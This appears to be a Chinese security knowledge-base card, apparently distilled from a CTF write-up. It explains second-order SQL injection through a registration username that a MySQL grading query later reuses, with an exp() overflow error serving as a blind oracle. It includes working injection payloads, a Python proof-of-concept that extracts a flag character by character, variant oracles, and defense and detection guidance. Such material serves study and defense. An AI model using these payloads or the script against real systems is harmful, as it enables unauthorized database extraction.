---
id: web-generic-sqli-register-username-second-order-grade-exp-error-oracle
title: 注册用户名二次注入答题计分 SQL：if(cond, exp(999999999999), 1) 溢出报错即 grade 0，作为布尔盲注 oracle 逐字符读 flag
type: scenario
domain: web
path: web/generic/sqli
technique: register-username-second-order-grade-exp-error-blind
tags:
- sqli
- mysql
- second-order
- blind
- error-oracle
- exp
- boolean
- php
- username
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1400
  verified_at: '2026-12-20T01:01:32+08:00'
  notes: 已对照原文核对二次注入判定（sky' 恒 0 vs sky'# 正常）、exp 溢出报错 oracle 与爆破脚本一致，逻辑成立；未实测复现；原文“整数溢出”已在卡内注明实为浮点溢出。
url: /docs/web/generic/sqli/web-generic-sqli-register-username-second-order-grade-exp-error-oracle/
draft: false
kb_aliases:
- 答题计分二次注入
- 用户名二次注入 exp 报错盲注
- exp(999999999999) 报错 oracle
- grade 0 布尔盲注
- 注册 username 二次注入 分数
- 二次注入 报错型布尔盲注
---

## 一句话结论

注册时写入的用户名会被后续答题计分接口从库/session 取出后拼进 SQL（二次注入）：注册 `sky'` 分数恒为 0、注册 `sky'#` 分数正常，说明计分语句拼接了用户名；该处只有“SQL 是否报错”可观测（报错→页面显示 grade 0），把条件包进 `if(cond, exp(999999999999), 1)`——条件真时 `exp` 超出 DOUBLE 范围报 ERROR 1690、页面显示 0 分，条件假时正常出分——就成了报错型布尔盲注。每猜一个字符注册一个用户名为 payload 的新账号 → 登录 → 提交答案 → 看响应是否含 `Your grades is 0`，逐字符读出 flag。

## 原理

- **二次注入路径**：注册阶段 username 经转义后安全入库（单引号在 MySQL 中还原为原始字符存下）；登录后计分接口（答题提交 `answer.php`）把该用户名（库/session 回读值）直接拼进 SQL，例如按用户名查询/更新成绩。第一段写入无注入，第二段拼接时触发。
- **判定注入点**：注册用户名 `sky'` 后计分 SQL 因未闭合引号语法出错 → 分数恒 0；注册 `sky'#` 用 `#` 注释掉后续引号 → 分数正常 → 可确认计分语句使用的是用户名，且可在其后用 `1' and ... #` 闭合注入。
- **报错布尔 oracle（exp 溢出）**：`if(cond, exp(999999999999), 1)` 中 cond 为真时 MySQL 计算 `exp(999999999999)`，结果远超 DOUBLE 上限，抛 `ERROR 1690 (22003): DOUBLE value is out of range`（原文称“整数溢出”，实为浮点函数溢出）；cond 为假返回 1，语句正常执行。应用对“SQL 报错”和“正常出分”的响应不同（报错页/分数 0 vs 正常成绩），这一位差异即布尔 oracle。
- **数据提取**：把 cond 写成 `(ascii(substr((select flag from flag limit 0,1),i,1))=j)`，对字符集逐位枚举；每轮把完整 payload 注册为新用户名（新账号避免重名），登录后 POST 答题接口，响应含 `Your grades is 0` 即条件真。
- **为何需要报错 oracle**：原文明确指出此处构造一般 bool 盲注不行、“必须让 SQL 语句报错”——计分逻辑没有回显，能利用的可观测差异只有“SQL 报错导致的 0 分”，因此选了可控的、只依赖条件求值的运行时错误作载体（`if()` 按分支求值，条件假时不计算 `exp`）。
- **流程注意**：登录查询本身对 username 做了转义/参数化（带引号的 payload 用户名仍能登录成功），只有后续计分语句二次拼接时出问题。

## 触发条件

- 注册用户名会原样落库，登录后计分/查询逻辑再把从库或 session 取出的用户名拼进 SQL。
- 页面对「SQL 执行报错」与「SQL 正常」有可区分响应（此处为 grade 0 vs 正常分数）。
- 数据库为 MySQL（`exp` 溢出报 1690 依赖 DOUBLE 范围），`exp`、`if`、`substr`、`ascii` 未被过滤。
- 可反复注册新账号（每猜一个字符换一个 username）。

## 利用步骤

1. 对照探测：分别注册 `sky'` 与 `sky'#`，提交答案看分数——前者恒 0、后者正常，确认计分 SQL 拼接用户名。
2. 验证 oracle：用 `1' and if(1,exp(999999999999),1)#` 注册并走完流程，应看到 grade 0；换成 `if(0,exp(999999999999),1)#` 分数正常。
3. 逐字符爆破：payload `1' and if((ascii(substr((select flag from flag limit 0,1),i,1))=j),exp(999999999999),1)#` 作为 username 注册 → 登录 → POST 答题接口 → 判断响应是否 `Your grades is 0`。
4. 字符集按 flag 常见格式枚举（`abcdef0123456789}` 等），逐位推进直到闭合。

## PoC

```python
import requests

BASE = 'http://TARGET'

def reg(username, password='1'):
    r = requests.post(BASE + '/register.php', data={'username': username, 'password': password})
    return r.headers['Set-Cookie'][10:-8]      # PHPSESSID

def oracle(session, username, password='1'):
    cookie = {'PHPSESSID': session}
    requests.post(BASE + '/login.php', data={'username': username, 'password': password}, cookies=cookie)
    r = requests.post(BASE + '/answer.php', data={'10.a': 'on'}, cookies=cookie)
    return 'Your grades is 0' in r.text           # SQL 报错 → 条件为真

flag = 'FLAG{'
for i in range(6, 100):
    for ch in 'abcdef0123456789}':
        payload = "1' and if((ascii(substr((select flag from flag limit 0,1),%d,1))=%d),exp(999999999999),1)#" % (i, ord(ch))
        s = reg(payload)
        if oracle(s, payload):
            flag += ch
            print(flag)
            break
```

说明：原文脚本为线性枚举、未做二分；`exp(999999999999)` 换成 `exp(710)` 效果相同（709 合法、710 溢出）。

## 变体与关联

- 报错 oracle 变体：`exp(710)`、`pow(2,1024)`、`cot(0)`、`floor(rand()*2)` + GROUP BY、`ST_GeomFromText` 非法参数、子查询返回多行等，见 [[web-generic-sqli-runtime-error-blind-oracle-exp-spatial-floor-subquery]]、[[web-generic-sqli-mysql-exp-710-boolean-oracle]]、[[web-generic-sqli-mysql-exp-error-injection-dump]]。
- 二次注入同型：[[web-generic-sqli-session-username-db-value-second-order-or-one]]（session 用户名进 `SELECT * FROM posts WHERE username=...`）、[[web-generic-sqli-mysql-innodb-table-stats-second-order-blind]]（session 用户名进 UPDATE 改密、成功/失败作 oracle）。
- oracle 替代：`if(cond, sleep(0.005), 0)` 用响应耗时判断；或有回显/报错文本时改 extractvalue 报错注入。
- 边界：计分接口参数化、用户名白名单校验、报错与正常响应不可区分、`exp`/`if` 被过滤时失效。

## 检测与防御

- 所有 SQL 用参数化查询/预处理语句，禁止把库/session 回读的字符串再拼进 SQL。
- 用户名等注册字段做字符集白名单（如仅字母数字下划线）与长度限制。
- 统一错误处理：SQL 报错不向用户呈现不同页面/状态；关闭 `display_errors`，记录到服务端日志。
- 检测：请求参数中出现 `exp(`、`if(`、`ascii(substr(`、`select` 子查询、`#` 注释；账号名含引号/括号/逗号的异常注册；短时间内大量注册 + 答题的自动化模式。
